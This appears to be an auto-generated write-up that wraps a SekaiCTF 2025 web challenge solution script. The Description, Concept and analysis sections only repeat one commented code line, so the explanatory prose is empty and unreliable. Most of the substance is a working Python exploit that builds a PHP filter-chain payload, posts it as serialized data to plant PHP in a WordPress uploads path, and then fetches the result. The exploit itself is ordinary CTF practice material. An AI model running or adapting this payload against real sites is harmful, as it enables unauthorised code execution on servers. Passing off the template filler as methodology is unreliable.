# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EAA8919E5716E33D`
> Repository: project-sekai-ctf/sekaictf-2025
> Original path: web/fancy-web/solution/solve.py
> Source: https://github.com/project-sekai-ctf/sekaictf-2025/blob/683dd81ae520581add40ec21c4819866e28cbde4/web/fancy-web/solution/solve.py
> License: GPL
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Sekaictf 2025
**Difficulty:** 

## Description

URL = "http://{target_ip}:9100" # content = base64.b64encode(content.encode()).decode()

## Concept

URL = "http://{target_ip}:9100" # content = base64.b64encode(content.encode()).decode()

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- web_exploitation
- PHP
- Python

## Tools

python

## Phases

### analysis: Review the documented script

URL = "http://{target_ip}:9100" # content = base64.b64encode(content.encode()).decode()

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
import httpx
import asyncio
from subprocess import Popen, PIPE

URL = "http://localhost"
# URL = "http://{target_ip}:9100"

def payload(payload):
    filter_chain = Popen(['python3', 'filter_chain.py', '--chain', payload], stdout=PIPE, stderr=PIPE)
    filter_chain = filter_chain.stdout.read().decode('utf-8').strip()
    return Popen(['php', 'solve.php', filter_chain], stdout=PIPE, stderr=PIPE).stdout.read().decode('utf-8')

class BaseAPI:
    def __init__(self, url=URL) -> None:
        self.c = httpx.AsyncClient(base_url=url, timeout=10)

    def serialize(self, payload: str) -> None:
        # content = base64.b64encode(content.encode()).decode()
        return self.c.post("/", data={"serialized_data": payload, "generate": "Generate"})
    
class API(BaseAPI):
    ...

async def main():
    api = API()
    res = await api.serialize(payload(" /var/www/html/wp-content/uploads/this_is_secret_folder_dont_touch_it');?>"))
    print(res.text)
    res = await api.c.get("/wp-content/uploads/this_is_secret_folder_dont_touch_it")
    print(res.text)

if __name__ == "__main__":
    asyncio.run(main())
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `project-sekai-ctf/sekaictf-2025`
- Path: `web/fancy-web/solution/solve.py`
- Commit: `683dd81ae520581add40ec21c4819866e28cbde4`
- URL: https://github.com/project-sekai-ctf/sekaictf-2025/blob/683dd81ae520581add40ec21c4819866e28cbde4/web/fancy-web/solution/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
